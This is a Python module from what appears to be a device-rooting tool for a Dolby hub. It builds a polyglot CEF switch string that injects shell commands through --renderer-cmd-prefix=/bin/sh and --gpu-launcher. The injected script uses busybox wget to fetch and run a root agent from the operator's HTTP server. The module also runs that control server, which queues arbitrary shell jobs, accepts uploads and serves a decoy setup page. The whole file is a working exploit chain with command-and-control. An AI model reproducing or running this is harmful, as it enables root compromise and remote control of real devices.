"""Control server and the flag_devtools payload that reaches it.

The hub's CEF app runs as root with --no-sandbox, and the CLI's own
``devtools set-cmdline-switch`` writes an arbitrary string to
``/usr/dolby/data/poweruser/flag_devtools``. That file is read twice: the GUI
splits it on whitespace and keeps the tokens that are whitelisted switches, and
CEF then runs it through ``/bin/sh`` because
``--browser-subprocess-path`` points at it and ``--renderer-cmd-prefix`` is
``/bin/sh``. Semicolons separate shell commands, so the same bytes are both a
switch list and a root shell script.

The script fetches the agent from this server, starts it (the agent daemonises
itself) and then execs the real GUI binary so the hub's browser keeps running.
"""
import json
import os
import socket
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from . import blobs, util

FLAG_PATH = "/usr/dolby/data/poweruser/flag_devtools"
AGENT_PATH = "/tmp/.dvh-agent"
PIDFILE = "/tmp/.dvh-agent.pid"
WORKDIR = "/tmp/.dvh"
# The CEF browser, which is what a renderer has to go back to being. NOT
# /usr/bin/gui: that is the Qt launcher that starts this one, and exec'ing it
# from a renderer makes a second browser, whose renderers make a third.
BROWSER_BINARY = "/usr/bin/wal-e"
GUI_BINARY = BROWSER_BINARY
AGENT_SRC = None   # resolved through blobs.path("hub", "agent.py")


# The hub stores about 256 characters of command-line switch and silently
# drops the rest. Measured on a unit: 234 chars came back whole, 297 came back
# ending mid-word with the `exec` at the end missing. So the switch stays small
# and everything else lives in a script it fetches.
# 255 is where the hub actually cuts; 245 leaves room for a long address
# without letting anything sizeable through unnoticed.
SWITCH_LIMIT = 245

SCRIPT_PATH = "/tmp/.r"


# The ways of getting the hub's browser to run a shell, in the order a run
# tries them. Each is (switches, whether the browser arrives as $1).
#
#   renderer  what every release so far has used. Proven on WAE 72, and dead on
#             WAE 67: it names --browser-subprocess-path, and on that firmware
#             naming that path stops the browser rendering even when nothing
#             can execute.
#   zygote    the two-word prefix, no subprocess path. Linux launches the
#             zygote directly rather than through the service manager that
#             WAE 67 has no native services for, which makes it the likeliest
#             to survive there. Renders and executes on WAE 72.
#   gpu       the same on the GPU process, which exists even when nothing is
#             drawn. Renders and executes on WAE 72.
SHAPES = {
    "renderer": (("--renderer-cmd-prefix=/bin/sh", "--gpu-launcher=/bin/sh",
                  "--browser-subprocess-path=%(flag)s"), False),
    "zygote": (("--zygote-cmd-prefix='/bin/sh %(flag)s'",), True),
    "gpu": (("--gpu-launcher='/bin/sh %(flag)s'",), True),
}
SHAPE_ORDER = ("renderer", "zygote", "gpu")


def payload(server, port, cdp_port=9222, gui=BROWSER_BINARY, flag_path=FLAG_PATH, shape="renderer"):
    """The polyglot flag_devtools string: a CEF switch list and a tiny script.

    All it does is fetch the real script and run it. That keeps this string far
    below the hub's silent 256-character limit, and means anything added later
    goes in the script rather than here, where it would be truncated away.

    `--gpu-launcher` is set as well as `--renderer-cmd-prefix`, because a
    browser with no page open still starts a GPU process - and a unit was found
    whose browser never draws anything, where a renderer prefix alone can never
    fire.

    It ends by exec'ing the browser binary with the arguments the renderer was
    launched with, so the process goes back to being the renderer CEF asked
    for. Handing it to the launcher instead starts another browser, and that
    multiplies: 7 launchers and 19 browsers in 30 seconds, measured.
    """
    url = "http://%s:%d/s" % (server, port)
    if shape not in SHAPES:
        raise ValueError("no payload shape called %r" % shape)
    switches, argv0 = SHAPES[shape]
    switches = [sw % {"flag": flag_path} for sw in switches]
    # Where the switch file reaches the shell through the prefix, the browser
    # is already $1 and naming a path of our own would throw away the
    # arguments CEF gave the child - which is what multiplied browsers once.
    script = ";".join([
        "busybox wget -q -O %s %s" % (SCRIPT_PATH, url),
        "sh %s" % SCRIPT_PATH,
        'exec "$@"' if argv0 else 'exec %s "$@"' % gui,
    ])
    if cdp_port:
        switches.insert(0, "--remote-debugging-port=%d" % cdp_port)
    out = "%s ;%s;" % (" ".join(switches), script)
    if len(out) > SWITCH_LIMIT:
        raise ValueError(
            "the payload is %d characters and the hub keeps about %d, dropping "
            "the rest without saying so. Put it in the script instead."
            % (len(out), SWITCH_LIMIT))
    return out


def run_script(server, port, agent_path=AGENT_PATH, browser=BROWSER_BINARY):
    """What the switch fetches and runs, where length does not matter.

    Marks that it got here before Python is involved, which splits "the payload
    never ran" from "it ran and the agent would not start" - two failures that
    look identical from this end and need opposite fixes.

    Tries more than one Python, because a hub that has none is a real
    possibility and `python3` missing would otherwise look like silence.
    """
    base = "http://%s:%d" % (server, port)
    return "\n".join([
        "#!/bin/sh",
        "busybox wget -q -O /dev/null %s/m/here" % base,
        # The switch ends by exec'ing the browser binary, which has only ever
        # been checked on one firmware. If that path is wrong the subprocess
        # dies after this script instead of becoming the renderer it was meant
        # to be, and the browser may stop spawning them.
        "[ -x %s ] || busybox wget -q -O /dev/null %s/m/nobrowser"
        % (browser, base),
        "busybox wget -q -O %s %s/a" % (agent_path, base),
        "busybox wget -q -O /dev/null %s/m/fetched" % base,
        "for p in python3 python /usr/bin/python3 /usr/bin/python; do",
        "  command -v $p >/dev/null 2>&1 || continue",
        "  busybox wget -q -O /dev/null %s/m/python" % base,
        "  $p %s && exit 0" % agent_path,
        "done",
        "busybox wget -q -O /dev/null %s/m/nopython" % base,
        "",
    ])


# What the flag file must contain for the payload to be in it. These are the
# two halves of the trick - the shell injection and the switch that makes CEF
# run the file through /bin/sh - so neither can be absent from a live payload,
# and a check against them cannot rot the way a check against a path did.
# A payload is the script path plus some way of getting a shell to run the
# file. The second half is a list and not one switch on purpose: when a new
# shape was added that prefixes the zygote instead of the renderer, a check
# for the renderer switch alone called it "not a payload" - which would have
# let `clear_payload` report a unit clean with root still armed on it.
PAYLOAD_HOOKS = ("--renderer-cmd-prefix=", "--zygote-cmd-prefix=",
                 "--gpu-launcher=", "--utility-cmd-prefix=",
                 "--browser-subprocess-path=")


def looks_like_payload(text):
    """Is this flag-file content one of ours?

    Used both ways round: to confirm a payload was stored, and to confirm one
    was removed. Testing for something the payload no longer contains made the
    first fail on every stock unit and the second pass on every unit.
    """
    return bool(text) and SCRIPT_PATH in text and any(h in text for h in PAYLOAD_HOOKS)


def plain_switches(cdp_port=9222):
    """What to leave behind instead of the payload. Empty string means none."""
    return "--remote-debugging-port=%d" % cdp_port if cdp_port else ""


def local_ip(peer):
    """The address of ours that `peer` would reply to."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((peer, 9))
        return s.getsockname()[0]
    finally:
        s.close()


def spawn_renderer(host, cdp_port=9222, timeout=8.0):
    """Ask the hub's browser to open a page, which spawns a renderer.

    The payload is a renderer command prefix: no renderer, no payload. A unit
    was found running its browser with `/json/list` empty - nothing drawn, so
    nothing to prefix - and waiting for the GUI to produce one by itself is
    waiting on something that may never happen.

    Chrome 67 serves `/json/new?<url>` over the same debugging port our switch
    opened. Returns what it said, or None.
    """
    import urllib.request

    url = "http://%s:%d/json/new?about:blank" % (host, cdp_port)
    try:
        req = urllib.request.Request(url, method="PUT")
        with urllib.request.urlopen(req, timeout=timeout) as f:
            return f.read().decode("utf-8", "replace")
    except Exception:
        pass
    try:                       # Chrome 67 and older answer a plain GET
        with urllib.request.urlopen(url, timeout=timeout) as f:
            return f.read().decode("utf-8", "replace")
    except Exception as e:
        util.debug("could not open a page on %s: %s" % (url, e))
        return None


def create_target(host, cdp_port=9222, url="about:blank", timeout=12.0):
    """Ask the browser to make a page, over its own DevTools websocket.

    The HTTP `/json/new` route answers 500 on CEF, but the browser-level
    websocket is a separate implementation and CEF supports part of the Target
    domain over it. A page here means a renderer, and a renderer is the only
    thing that runs the payload - so this works even on a unit whose app will
    not load anything, which is the state that stopped every other approach.

    Returns (ok, what the browser said).
    """
    import json as _json
    import urllib.request
    from . import dapi

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            ws = _json.loads(f.read().decode("utf-8", "replace")).get(
                "webSocketDebuggerUrl") or ""
    except Exception as e:
        return False, "no /json/version: %s" % e
    if "/devtools/" not in ws:
        return False, "this browser offers no debugger websocket"
    path = ws[ws.index("/devtools/"):]

    sock = None
    try:
        sock = dapi._Socket(host, cdp_port, False, timeout, path=path)
        sock.send(_json.dumps({"id": 1, "method": "Target.createTarget",
                               "params": {"url": url}}))
        for _ in range(6):
            reply = sock.recv()
            if reply is None:
                break
            try:
                msg = _json.loads(reply)
            except ValueError:
                continue
            if msg.get("id") != 1:
                continue
            if "error" in msg:
                return False, str(msg["error"])[:200]
            return True, str(msg.get("result"))[:200]
        return False, "the browser never answered Target.createTarget"
    except Exception as e:
        return False, "%s: %s" % (e.__class__.__name__, e)
    finally:
        try:
            if sock:
                sock.close()
        except Exception:
            pass


def browser_command_line(host, cdp_port=9222, timeout=8.0):
    """What the hub's browser says it was started with, or None.

    The one question nothing else answers: the debugging port being open
    proves `--remote-debugging-port` was applied, and nothing more. wal-e
    parses the custom switches itself and has a whitelist - "Unsupported id
    for remote-debugging-port" is one of its own strings - so a firmware that
    keeps that one and drops `--renderer-cmd-prefix` looks exactly like a
    firmware that keeps both.

    Read-only, over the debugging port that is already open.
    """
    import json as _json
    import urllib.request
    from . import dapi

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            ws = _json.loads(f.read().decode("utf-8", "replace")).get(
                "webSocketDebuggerUrl") or ""
    except Exception:
        return None
    if "/devtools/" not in ws:
        return None
    sock = None
    try:
        sock = dapi._Socket(host, cdp_port, False, timeout,
                            path=ws[ws.index("/devtools/"):])
        for i, method in enumerate(("Browser.getBrowserCommandLine",
                                    "SystemInfo.getProcessInfo"), start=1):
            sock.send(_json.dumps({"id": i, "method": method}))
            for _ in range(8):
                reply = sock.recv()
                if reply is None:
                    break
                try:
                    msg = _json.loads(reply)
                except ValueError:
                    continue
                if msg.get("id") != i:
                    continue
                if "error" in msg:
                    break
                got = msg.get("result") or {}
                args = got.get("arguments")
                if args:
                    return " ".join(args)
                if got:
                    return _json.dumps(got)[:1000]
                break
        return None
    except Exception:
        return None
    finally:
        try:
            if sock:
                sock.close()
        except Exception:
            pass


def browser_answers(host, cdp_port=9222, timeout=5.0):
    """Is there a live browser behind the debugging port, or just a socket?

    When wal-e restarts, the outgoing process keeps tcp/9222 until it exits
    and the incoming one logs "Cannot start http server for devtools" - so the
    port is open, the browser that owns it is dying, and the live browser has
    no debugging port at all. A TCP connect cannot tell those apart; asking
    for /json/version can.
    """
    import json as _json
    import urllib.request

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            got = _json.loads(f.read().decode("utf-8", "replace"))
        return got.get("Browser") or "a browser that would not name itself"
    except Exception:
        return None


def has_page(host, cdp_port=9222, timeout=5.0):
    """Does the hub's browser have any page open?

    A page means a renderer, and a renderer is the only thing that runs the
    payload. An empty list here, with the port open, is the exact state in
    which nothing will ever happen however long anybody waits.
    """
    import json as _json
    import urllib.request

    try:
        with urllib.request.urlopen("http://%s:%d/json/list" % (host, cdp_port),
                                    timeout=timeout) as f:
            return bool(_json.loads(f.read().decode("utf-8", "replace")))
    except Exception:
        return False


def open_port_lines(port):
    """How to let tcp/<port> in, on whichever system this is."""
    if sys.platform.startswith("win"):
        return ["allow it through Windows Defender Firewall on private networks, or in "
                "an admin PowerShell:",
                '  New-NetFirewallRule -DisplayName dolby-liberace -Direction Inbound '
                '-Protocol TCP -LocalPort %d -Action Allow' % port]
    return ["open it with whichever one this machine uses:",
            "  sudo ufw allow %d/tcp" % port,
            "  sudo firewall-cmd --add-port=%d/tcp" % port,
            "  sudo iptables -I INPUT -p tcp --dport %d -j ACCEPT" % port]


def why_nothing_came_back(where, port, hub_answers=None, software=None, stages=(),
                          drew=0, ran=0, rendered=(), cmdline=None):
    """Both reasons the agent never arrived, and which the evidence favours.

    Zero fetches means either this machine cannot be reached on tcp/<port>, or
    the payload never ran on the hub. Saying "it is the firewall" when it is
    not sends people to check something already correct, so this says what is
    known and what it implies rather than picking one.
    """
    if ran and not stages:
        return [
            "the hub fetched the script, so the payload DID run and the network "
            "is fine - but none of the script's own marks came back.",
            "that means the script started and stopped early. The first thing it "
            "does is `busybox wget`, so a firmware without busybox would look "
            "exactly like this.",
            "`diagnose` records what the unit has; send that file.",
        ]
    if drew and not stages:
        out = ["the hub fetched the page this tool lent it %d time(s), so it can "
               "reach this computer and tcp/%d is not the problem." % (drew, port)]
        if "js" in rendered:
            out += [
                "JavaScript from that page RAN on the hub, so a renderer exists "
                "and our command prefix is not reaching it. This firmware's "
                "browser is dropping `--renderer-cmd-prefix`: it keeps the "
                "debugging port, which is why tcp/9222 is open, and that is not "
                "the same thing.",
                "nothing more can be done through the renderer on this unit. "
                "Send a `diagnose` file - it now asks the browser for its own "
                "command line, which says which switches survived.",
            ]
        elif "page" in rendered:
            out += [
                "something parsed the page but no JavaScript ran, so whatever "
                "loaded it is not a live renderer.",
            ]
        else:
            out += [
                "but nothing in that page ever came back - no image, no "
                "JavaScript - so nothing is actually rendering it. The fetch is "
                "the hub checking the address is reachable before handing it to "
                "its browser, not the browser drawing it.",
            ]
        if cmdline:
            out.append("the browser says it was started with: %s" % cmdline[:400])
        return out
    if stages:
        return [
            "the payload DID run on the hub (%d marks), and the hub reached this "
            "machine to say so - so the network is fine and tcp/%d is open."
            % (len(stages), port),
            "what is not happening is the agent starting. It is a Python script "
            "run as `python3 /tmp/.dvh-agent`, so the likely causes are no "
            "python3 on this firmware, or it starting and dying.",
            "`diagnose` records this; send that file.",
        ]
    lines = ["nothing has come back from the hub, so the agent has not run. "
             "Two things cause that:"]
    lines.append("  1. this machine cannot be reached on tcp/%d" % port)
    lines.append("  2. the payload did not run on the hub")
    if hub_answers:
        lines += [
            "the hub answers its own control channel, so it is alive and this "
            "computer can reach it - which makes 2 more likely than 1, though "
            "reaching the hub proves nothing about the hub reaching us.",
        ]
        if software:
            lines.append("its software is %s; the payload is known to work on 5.0.3.436, "
                         "and newer builds may not allow it." % software)
    else:
        lines.append("the hub is not answering its control channel either, so it may "
                     "simply not be up yet.")
    lines.append("for 1, the hub has to reach %s:" % where)
    lines += open_port_lines(port)
    lines.append("inbound tcp/%d is the only port that has to be open; everything else "
                 "is outbound to the unit." % port)
    return lines


class _Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"
    server_version = "dvh/1"

    def log_message(self, *a):
        pass

    @property
    def ctl(self):
        return self.server.ctl

    def _send(self, body, ctype="text/plain", code=200):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except OSError:
            pass

    @property
    def runid(self):
        return self.headers.get("X-Dvh-Run") or ""

    def do_GET(self):
        peer = self.client_address[0]
        path = self.path.split("?", 1)[0]
        if path == "/a":
            self.ctl.agent_fetches += 1
            self.ctl.note("%s fetched the agent" % peer)
            self._send(self.ctl.agent_source(), "text/x-python")
        elif path == "/job":
            self._send(self.ctl.take_job(peer, self.runid), "application/json")
        elif path.startswith("/f/"):
            name = os.path.basename(path[3:])
            full = os.path.join(self.ctl.servedir, name)
            if not os.path.isfile(full):
                self._send("no such file", code=404)
                return
            with open(full, "rb") as f:
                data = f.read()
            self.ctl.note("%s downloaded %s (%s)" % (peer, name, util.human(len(data))))
            self._send(data, "application/octet-stream")
        elif path == "/s":
            # the real script: the switch only has room to fetch this
            self.ctl.script_fetches += 1
            if self.ctl.script_fetches == 1:
                util.ok("the hub fetched the script, so the payload is running on it")
            self.ctl.note("%s fetched the script - the payload is running" % peer)
            self._send(self.ctl.run_script(), "text/plain")
        elif path.startswith("/m/"):
            self.ctl.mark(peer, path)
            self._send("ok")
        elif path == "/oob":
            # Something for an un-set-up hub to draw. Drawing it is the whole
            # point: it makes the browser spawn a renderer, and the renderer
            # is what runs the payload.
            self.ctl.oob_fetches += 1
            if self.ctl.oob_fetches == 1:
                util.ok("the hub fetched the page we lent it, so it can reach this "
                        "computer; whether anything is rendering it follows")
            self.ctl.note("%s fetched the setup page" % peer)
            # The page reports what it reached. An <img> load means something
            # parsed the HTML; the fetch means JavaScript ran, and JavaScript
            # only runs in a renderer - which is the thing the payload needs
            # and the thing we cannot otherwise see.
            self._send(
                "<!doctype html><title>setup</title>"
                "<body style='background:#111;color:#ccc;font:16px sans-serif'>"
                "<p>Configuring this unit. You can close this.</p>"
                "<img src='/m/page' width='1' height='1' alt=''>"
                "<script>fetch('/m/js').catch(function(){"
                "new Image().src='/m/js';});</script>",
                "text/html")
        elif path == "/ping":
            self._send("ok")
        else:
            self._send("", code=404)

    def do_POST(self):
        peer = self.client_address[0]
        path = self.path.split("?", 1)[0]
        n = int(self.headers.get("Content-Length") or 0)
        body = b""
        while len(body) < n:
            chunk = self.rfile.read(min(1 << 20, n - len(body)))
            if not chunk:
                break
            body += chunk
        if path == "/hello":
            try:
                self.ctl.on_hello(peer, json.loads(body.decode("utf-8")), self.runid)
            except ValueError:
                self.ctl.note("%s sent an unreadable hello" % peer)
        elif path.startswith("/result/"):
            self.ctl.on_result(path[len("/result/"):], body)
        elif path.startswith("/upload/"):
            name = os.path.basename(path[len("/upload/"):])
            dest = os.path.join(self.ctl.uploaddir, name)
            with open(dest, "wb") as f:
                f.write(body)
            self.ctl.note("%s uploaded %s (%s)" % (peer, name, util.human(len(body))))
            self.ctl.uploads[name] = dest
        self._send("ok")


class _Server(ThreadingHTTPServer):
    """One hub's control server, and only one.

    `allow_reuse_address` is off on purpose. With it on - which is the default -
    a second server asking for a port that is already serving binds it anyway,
    and then two runs share a port: each agent's requests land on whichever
    server accepts first, the runid check tells the wrong agent to stand down,
    and both runs break. Off, the second bind fails and the caller steps to the
    next port, which is what keeps several units apart.
    """

    allow_reuse_address = False
    daemon_threads = True


class Control:
    """HTTP control channel to the on-hub agent."""

    def __init__(self, hub_host, port=8399, servedir=None, uploaddir=None, bind="0.0.0.0",
                 tries=20, runid=None, prefer=None):
        self.hub_host = hub_host
        self.advertise = local_ip(hub_host)
        self.servedir = servedir or os.getcwd()
        self.uploaddir = uploaddir or os.getcwd()
        self.uploads = {}
        self.facts = None
        self.hello_at = None
        # whether the hub ever reached us at all. The difference between
        # 'it could not connect' and 'it connected and then went wrong' is
        # the difference between a blocked port and a real fault.
        self.agent_fetches = 0
        # the hub loading the page we lent it, and the hub fetching the real
        # script: both are the hub opening a connection to this computer, and
        # both say how far it got
        self.oob_fetches = 0
        self.script_fetches = 0
        # what the lent page itself reported: it being parsed, and JavaScript
        # running in it. Kept apart from `stages`, which is the payload's own
        # progress - one is the hub drawing something, the other is our code
        # running as root, and reading the first as the second would be the
        # worst thing this tool could say.
        self.page_marks = []
        # how far the payload's own script got, as it reports each step
        self.stages = []
        # The id identifies the agent this tool is driving on THIS hub, not one
        # invocation of it: a later command has to recognise the agent an earlier
        # one left running, or it would tell it to stand down and go through the
        # CLI all over again. The caller passes the id it keeps per hub.
        self.runid = runid or uuid.uuid4().hex[:12]
        self._strangers = set()
        self._lock = threading.Lock()
        self._queue = []
        self._results = {}
        self._next_id = 1
        # the machine this runs on is often shared, so step past a busy port
        last = None
        # `prefer` is the port an agent already on the hub is polling, which
        # is worth one try before the ordinary scan; everything after it
        # starts from the base port again so the choice does not drift
        # upwards run after run as ports sit in TIME_WAIT.
        order = ([prefer] if prefer and prefer != port else []) + \
            list(range(port, port + max(tries, 1)))
        for candidate in order:
            try:
                self.httpd = _Server((bind, candidate), _Handler)
                self.port = candidate
                break
            except OSError as e:
                last = e
        else:
            raise OSError("no free port in %d..%d (%s)" % (port, port + tries - 1, last))
        if self.port != port:
            util.warn("port %d was busy, using %d" % (port, self.port))
        self.httpd.ctl = self
        self.httpd.daemon_threads = True
        self._thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    # ---- lifecycle ------------------------------------------------------
    def __enter__(self):
        self._thread.start()
        util.info("control server on %s:%d (hub reaches us at %s)"
                  % (self.httpd.server_address[0], self.port, self.advertise))
        return self

    def __exit__(self, *exc):
        self.httpd.shutdown()
        self.httpd.server_close()
        return False

    def note(self, msg):
        util.debug(msg)

    def agent_source(self):
        src = blobs.read("hub", "agent.py").decode("utf-8")
        return (src.replace("__SERVER__", "http://%s:%d" % (self.advertise, self.port))
                   .replace("__HUBID__", self.hub_host)
                   .replace("__RUNID__", self.runid))

    def run_script(self):
        return run_script(self.advertise, self.port)

    def payload(self, cdp_port=9222, gui=GUI_BINARY, shape="renderer",
                flag_path=FLAG_PATH):
        return payload(self.advertise, self.port, cdp_port=cdp_port, gui=gui,
                       shape=shape, flag_path=flag_path)

    # ---- agent side -----------------------------------------------------
    STAND_DOWN = json.dumps({"op": "exit", "id": -1, "rm": []})

    def take_job(self, peer, runid=""):
        # An agent left over from an earlier run polls this server too, and it
        # would otherwise take a job and then be restarted in the middle of it.
        # Each run has its own id, baked into the agent it serves, so anything
        # else is told to go away.
        if runid != self.runid:
            with self._lock:
                if peer not in self._strangers:
                    self._strangers.add(peer)
                    util.warn("an agent that is not ours is polling from %s; telling it "
                              "to stop" % peer)
            return self.STAND_DOWN
        with self._lock:
            if not self._queue:
                return ""
            return json.dumps(self._queue.pop(0))

    def on_result(self, job_id, body):
        with self._lock:
            try:
                self._results[int(job_id)] = json.loads(body.decode("utf-8"))
            except (ValueError, TypeError):
                self._results[int(job_id)] = {"ok": False, "error": "unreadable result"}

    def on_hello(self, peer, facts, runid=""):
        if runid != self.runid:
            util.debug("ignoring a hello from an agent of an earlier run (%s)" % peer)
            return
        self.facts = facts
        self.hello_at = time.time()
        util.ok("agent checked in from %s as uid %s (%s)"
                % (peer, facts.get("uid"), facts.get("cpu", "unknown cpu")))

    # ---- tool side ------------------------------------------------------
    HINT_AFTER = 25          # seconds of silence that mean the firewall
    SAY_EVERY = 30           # so the terminal does not look dead
    # three fetches of the lent page with nothing rendering it is already
    # conclusive, and the run used to sit for another ten minutes
    NOT_RENDERING_AFTER = 90

    def wait_hello(self, timeout=240, since=None, hint_after=None):
        """Block until the agent checks in. Returns its facts, or None.

        Waiting here in silence is what a blocked port looks like, so this says
        what it is seeing. If nothing has even fetched the agent after
        `hint_after` seconds, the hub cannot open a connection to us and the
        way to fix that is printed there and then - the run keeps waiting, in
        case the network is merely slow, but the person watching is told.
        """
        hint_after = self.HINT_AFTER if hint_after is None else hint_after
        started = time.time()
        deadline = started + timeout
        hinted = False
        said_dead = False
        said = started
        while time.time() < deadline:
            if self.hello_at and (since is None or self.hello_at > since):
                return self.facts
            waited = time.time() - started
            if not hinted and waited >= hint_after and not self.reached_us():
                hinted = True
                for i, line in enumerate(self.nothing_back()):
                    (util.warn if i == 0 else util.info)(line)
                util.info("still waiting, in case it is only slow")
            elif (not said_dead and waited >= self.NOT_RENDERING_AFTER
                  and self.oob_fetches >= 3 and not self.page_marks):
                said_dead = True
                util.warn("the hub has fetched our page %d times and not once "
                          "rendered it - no image, no JavaScript came back. So "
                          "nothing on this unit is drawing it, and a renderer "
                          "command prefix has nothing to attach to."
                          % self.oob_fetches)
                util.info("that is what is being checked by whatever fetches the "
                          "address every 15 seconds; its browser never gets as "
                          "far as a page.")
                util.info("the unit will say why itself: run `dolby-liberace "
                          "syslog %s` and send that file." % self.hub_host)
                util.info("still waiting, in case this unit is only slow")
            elif time.time() - said >= self.SAY_EVERY:
                said = time.time()
                util.info("still waiting for the hub to call back (%ds)" % waited)
            time.sleep(1.0)
        return None

    def reached_us(self):
        """Has the hub opened any connection to this computer at all?

        Anything it fetched answers the firewall question, so the hint about
        opening a port is worse than useless once one of these has arrived.
        """
        return bool(self.agent_fetches or self.oob_fetches or self.script_fetches
                    or self.stages or self.page_marks)

    def mark(self, peer, path):
        """A stage mark from the payload: /m/<stage>.

        Only sent once, after the agent is downloaded. Its value is that it
        arrives at all: the hub ran our script and reached this machine.
        """
        meaning = {
            "here": "the payload ran: a renderer or the GPU process started our "
                    "shell, and the hub can reach this computer",
            "fetched": "the agent was downloaded",
            "python": "a Python was found and is being tried",
            "nobrowser": "%s is NOT on this hub, so the switch cannot hand the "
                         "process back to being a renderer - the exec at the end "
                         "of it names the wrong binary on this firmware"
                         % BROWSER_BINARY,
            "nopython": "NO PYTHON on this hub - the agent cannot run, and that "
                        "is the whole problem, not the network",
        }
        page = {
            "page": "the hub's browser PARSED our page, so it really is "
                    "rendering it and not just checking the address",
            "js": "JavaScript RAN in the hub's browser, so a renderer exists. "
                  "The payload is a renderer command prefix, so if it has not "
                  "run, this firmware is not applying that switch",
        }
        stage = path.strip("/").split("/")[-1]
        with self._lock:
            if stage in page:
                first = stage not in self.page_marks
                self.page_marks.append(stage)
            else:
                first = stage not in [s for s, _ in self.stages]
                self.stages.append((stage, ""))
        if not first:
            return
        say = util.fail if stage == "nopython" else util.ok
        say("the hub says: %s" % (page.get(stage) or meaning.get(stage, stage)))

    def spawn_renderer_on(self, host, cdp_port=9222):
        """Get a renderer to exist, so there is something to prefix.

        Two ways, in order of how little they disturb the unit:

          * ask the browser for a page. Works on real Chrome; the hub runs CEF,
            whose DevTools server answers /json/new with a 500, so this usually
            does nothing.
          * wake the unit. A hub with no screen or in power saving draws
            nothing, and a browser with nothing drawn has no renderer - which
            is the state found on a unit where the payload never ran. `wake`
            is what happens when somebody walks into the room.
        """
        if has_page(host, cdp_port):
            # Nothing to do. Waking and restarting a unit that is already
            # drawing is a method call on somebody's appliance for no reason -
            # the hub logs it as WAKE SYSTEM - and a restart it does not need
            # can cost it its debugging port.
            util.debug("the browser already has a page, so nothing needs "
                       "starting")
            return True
        if spawn_renderer(host, cdp_port):
            return True
        # The browser's own websocket, before anything that depends on the
        # hub's software behaving: this needs no app, no settings and no setup.
        ok, said = create_target(host, cdp_port)
        if ok:
            util.ok("the browser made a page when asked over its debugger "
                    "websocket (%s) - that is a renderer, which runs the payload"
                    % said)
            return True
        util.info("the browser would not make a page on request: %s" % said)
        from . import dapi
        if not dapi.reachable(host, timeout=3.0):
            return False
        # In order of how little they disturb the unit. Each is a method call,
        # not a stored setting: a reboot undoes anything they do.
        # `startWale` and `restartWale` are alternatives, never a sequence.
        # On WAE 72 `startWale` is a no-op when the browser is already up; on
        # WAE 67 it starts a second one, and `restartWale` then a third.
        # Measured on K0005169: three wal-e instances at once, fighting over
        # the debugging port - `bind() returned an error, errno=98: Address
        # already in use` and `Cannot start http server for devtools`, which
        # leaves the one live browser with no debugging port at all.
        #
        # Nothing here noticed, because the check between the calls is
        # `has_page`, and on that firmware /json/list is refused outright, so
        # it answers False whatever the browser is doing.
        tried = []
        for obj, method, why in (
                ("device", "wake", "in case it was asleep"),
                ("appManager", "restartWale", "in case its app died or was never "
                                              "started - a unit was found reporting "
                                              "App.Status NOT_APPLICABLE, meaning no "
                                              "app at all")):
            try:
                with dapi.Dapi(host, timeout=15.0) as d:
                    d.call(obj, method)
                tried.append(method)
                util.info("called %s.%s, %s" % (obj, method, why))
            except Exception as e:
                util.debug("%s.%s did not go through: %s" % (obj, method, e))
            if has_page(host, cdp_port):
                util.ok("the hub's browser has a page now, so a renderer can run "
                        "the payload")
                return True
        if "restartWale" not in tried:
            # only if the restart itself was refused, and only then: this is
            # the call that makes a second browser on the older firmware
            try:
                with dapi.Dapi(host, timeout=15.0) as d:
                    d.call("appManager", "startWale")
                tried.append("startWale")
                util.info("the restart was refused, so its app was started instead")
            except Exception as e:
                util.debug("appManager.startWale did not go through: %s" % e)
        return bool(tried)

    def nothing_back(self):
        """Why nothing has come back, worked out fresh at the moment of asking.

        Whether the hub answers its control channel is checked here rather than
        remembered, because it changes while a run is going - the service that
        serves it starts late - and the answer is only useful if it is current.
        """
        software = None
        answers = False
        try:
            from . import dapi
            answers = dapi.reachable(self.hub_host, timeout=3.0)
            if answers:
                with dapi.Dapi(self.hub_host, timeout=8.0) as d:
                    software = d.info().get("software")
        except Exception:
            pass
        return why_nothing_came_back("%s:%d" % (self.advertise, self.port),
                                     self.port, hub_answers=answers,
                                     software=software, stages=list(self.stages),
                                     drew=self.oob_fetches,
                                     ran=self.script_fetches,
                                     rendered=list(self.page_marks),
                                     cmdline=browser_command_line(self.hub_host))

    def call(self, op, timeout=300, **kw):
        """Queue one job and wait for its result."""
        with self._lock:
            job_id = self._next_id
            self._next_id += 1
            job = dict(kw)
            job["op"] = op
            job["id"] = job_id
            self._queue.append(job)
        deadline = time.time() + timeout
        while time.time() < deadline:
            with self._lock:
                if job_id in self._results:
                    return self._results.pop(job_id)
            time.sleep(0.3)
        raise TimeoutError("the agent did not answer job %d (%s) in %ds" % (job_id, op, timeout))

    def sh(self, cmd, timeout=300, check=True):
        res = self.call("sh", timeout=timeout, cmd=cmd, limit=max(timeout - 15, 20))
        if check and (not res.get("ok") or res.get("rc") not in (0, None)):
            raise RuntimeError("hub command failed (rc=%s): %s\n%s"
                               % (res.get("rc"), cmd, res.get("out", res.get("error", ""))))
        return res.get("out", "")

    def alive(self):
        # an idle agent backs its polling off to ten seconds, and it retries a
        # failed poll, so give it comfortably more than that to answer
        try:
            res = self.call("facts", timeout=45)
            return res.get("ok") and res.get("uid") == 0
        except TimeoutError:
            return False

    def stop_agent(self, rm=(), timeout=90):
        """Last job: remove our files and exit. Returns what the agent removed."""
        try:
            return self.call("exit", timeout=timeout, rm=list(rm))
        except TimeoutError:
            return None
